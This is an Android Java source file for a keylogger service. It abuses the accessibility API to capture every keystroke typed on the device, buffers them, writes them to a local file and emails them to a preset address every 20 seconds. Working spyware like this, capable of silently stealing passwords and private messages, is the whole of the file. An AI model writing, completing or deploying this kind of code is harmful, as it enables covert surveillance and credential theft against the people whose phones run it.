package com.klsservices.keylogger;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.SharedPreferences;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;

import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicLong;

public class KeyLoggerService extends AccessibilityService {

    private static final String TAG = "KLSService";
    private StringBuilder keyBuffer = new StringBuilder();
    private EmailSender emailSender;
    private SharedPreferences prefs;
    private volatile long lastSendTime = 0;
    private static final long SEND_INTERVAL = 20 * 1000; // Envoi toutes les 20 secondes

    // Interrupteur global : false = ne loggue plus rien
    public static volatile boolean loggingEnabled = true;
    private static volatile KeyLoggerService instance = null;

    // Dernier statut de config email, lu par MainActivity pour tv_status
    public static volatile String emailConfigStatus = "inconnu";
    public static final AtomicBoolean emailConfigured = new AtomicBoolean(false);

    // Compteurs de diagnostic affiches dans tv_status (sans logcat)
    public static final AtomicLong eventsReceived = new AtomicLong(0);
    public static final AtomicLong eventsKept = new AtomicLong(0);
    public static final AtomicLong eventsIgnored = new AtomicLong(0);

    public static KeyLoggerService getInstance() {
        return instance;
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        Log.d(TAG, "KeyLogger Service Connected");

        prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        emailSender = new EmailSender(this);

        // Diagnostic : verifier que les reglages email sont presents
        String from = prefs.getString("email_from", "");
        String to = prefs.getString("email_to", "");
        String pwd = prefs.getString("email_password", "");
        Log.d(TAG, "Settings check: from=" + (from.isEmpty() ? "<VIDE>" : from)
                + " to=" + (to.isEmpty() ? "<VIDE>" : to)
                + " password=" + (pwd.isEmpty() ? "<VIDE>" : "configure"));

        // NOTE volontaire : on n'appelle PAS setServiceInfo() ici.
        // La config du XML (accessibility_service_config.xml) fait foi ;
        // un setServiceInfo() manuel ecrasait la config et bloquait les evenements clavier.

        checkEmailConfig();
        startPeriodicCheck();
        Log.d(TAG, "Service pret - attente d'evenements clavier");
    }

    /** Recharge la configuration email (appele par MainActivity apres sauvegarde). */
    public void reloadSettings() {
        if (prefs != null) {
            checkEmailConfig();
            Log.d(TAG, "reloadSettings: emailConfigured=" + emailConfigured.get());
        }
    }

    /** Verifie et publie l'etat de la configuration email (pour tv_status). */
    private void checkEmailConfig() {
        String from = prefs.getString("email_from", "");
        String to = prefs.getString("email_to", "");
        String pwd = prefs.getString("email_password", "");

        if (from.isEmpty() || to.isEmpty() || pwd.isEmpty()) {
            emailConfigStatus = "non";
            emailConfigured.set(false);
        } else {
            emailConfigStatus = "oui";
            emailConfigured.set(true);
        }
    }

    public static boolean isEmailConfigured() {
        return emailConfigured.get();
    }

    /**
     * Timer periodique : garantit un checkAndSendEmail() toutes les SEND_INTERVAL
     * ms, Meme sans aucun evenement clavier. Avant, le check ne tournait que dans
     * onAccessibilityEvent() : si aucun event n'etait capture, aucun envoi n'etait
     * jamais tente et "Jamais envoye" restait fige sans diagnostic possible.
     */
    private void startPeriodicCheck() {
        new android.os.Handler(android.os.Looper.getMainLooper())
                .postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        try {
                            Log.d(TAG, "Timer periodique: buffer=" + keyBuffer.length()
                                    + " eventsRecus=" + eventsReceived.get());
                            checkAndSendEmail();
                        } catch (Exception e) {
                            Log.e(TAG, "Erreur dans le timer periodique", e);
                        }
                        // Relance le timer (toujours, meme en cas d'erreur)
                        new android.os.Handler(android.os.Looper.getMainLooper())
                                .postDelayed(this, SEND_INTERVAL);
                    }
                }, SEND_INTERVAL);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        // Logging desactive : on ignore tous les evenements
        if (!loggingEnabled) {
            return;
        }

        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            eventsReceived.incrementAndGet();
            CharSequence text = (event.getText() != null && !event.getText().isEmpty())
                    ? event.getText().get(0)
                    : null;

            if (text != null && text.length() > 0) {
                String charStr = text.toString();

                // Filtre frappe clavier : <= 3 caracteres (frappe, y compris events
                // Samsung en 3 chars). Au-dela = collage/autofill : ignore mais compte.
                if (charStr.length() <= 3) {
                    eventsKept.incrementAndGet();
                    keyBuffer.append(charStr);
                    Log.d(TAG, "Frappe capturee: '" + charStr + "' buffer=" + keyBuffer.length());

                    // Envoi periodique (20 s max)
                    checkAndSendEmail();
                } else {
                    eventsIgnored.incrementAndGet();
                    Log.d(TAG, "Fragment ignore (trop long, > 3 chars): len=" + charStr.length());
                }
            }
        }
    }

    private void checkAndSendEmail() {
        long now = System.currentTimeMillis();

        if (keyBuffer.length() == 0) {
            Log.d(TAG, "checkAndSendEmail: buffer vide, rien a envoyer (eventsRecus="
                    + eventsReceived.get() + " eventsGardes=" + eventsKept.get() + ")");
            return;
        }

        if (!emailConfigured.get()) {
            // Buffer non vide mais email non configure : ne pas envoyer, retenter la config
            checkEmailConfig();
            if (!emailConfigured.get()) {
                Log.w(TAG, "checkAndSendEmail: buffer non vide (" + keyBuffer.length()
                        + " chars) MAIS emails non configures - envoi ignore");
                return;
            }
        }

        boolean shouldSend;
        if (lastSendTime == 0) {
            // First ever send
            shouldSend = true;
        } else {
            shouldSend = (now - lastSendTime >= SEND_INTERVAL);
        }

        if (shouldSend) {
            Log.d(TAG, "checkAndSendEmail: DECLENCHEMENT envoi (" + keyBuffer.length() + " chars en buffer)");
            sendKeyLog();
        } else {
            Log.d(TAG, "checkAndSendEmail: attente, envoi dans ~"
                    + (SEND_INTERVAL - (now - lastSendTime)) / 1000 + "s");
        }
    }

    /** Flush le buffer vers fichier + email (utilisé par le bouton pause et onDestroy). */
    public void flushAndSend() {
        Log.d(TAG, "flushAndSend() demande (bouton/onDestroy), buffer=" + keyBuffer.length() + " chars");
        sendKeyLog();
    }

    /**
     * Envoi force par l'utilisateur (bouton "Envoyer un email de test").
     * Si le buffer est vide, envoie tout meme si le interval de 20 s n'est pas ecoule.
     * Retourne true si un envoi a ete lance, false sinon.
     */
    public boolean forceSendNow() {
        Log.d(TAG, "forceSendNow() demande, buffer=" + keyBuffer.length() + " chars");
        if (keyBuffer.length() == 0) {
            // Pas de frappe capturee : message explicite plutot qu'un echec silencieux
            emailSender.sendEmail("(AUCUNE frappe capturee - events recus: "
                    + eventsReceived.get() + ", gardes: " + eventsKept.get()
                    + ", ignores trop longs: " + eventsIgnored.get() + ")");
            return true;
        }
        sendKeyLog();
        return true;
    }

    private synchronized void sendKeyLog() {
        if (keyBuffer.length() == 0) {
            Log.d(TAG, "sendKeyLog: buffer vide, nothing to do");
            return;
        }

        String log = keyBuffer.toString();
        keyBuffer = new StringBuilder();
        lastSendTime = System.currentTimeMillis();

        Log.d(TAG, "sendKeyLog: AVANT envoi - " + log.length() + " chars, contenu='"
                + (log.length() > 60 ? log.substring(0, 60) + "..." : log) + "'");

        // Sauvegarde systématique dans un fichier local, a chaque envoi,
        // Meme si l'email echoue ensuite : les frappes ne se perdent jamais.
        LogWriter.saveLog(this, log);

        // Send by email
        emailSender.sendEmail(log);

        Log.d(TAG, "sendKeyLog: APRES envoi - email lance pour " + log.length() + " chars");
    }

    @Override
    public void onInterrupt() {
        Log.d(TAG, "KeyLogger Service Interrupted");
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        // Flush remaining buffer before destroying
        if (keyBuffer.length() > 0) {
            sendKeyLog();
        }
        instance = null;
        Log.d(TAG, "KeyLogger Service Destroyed");
    }
}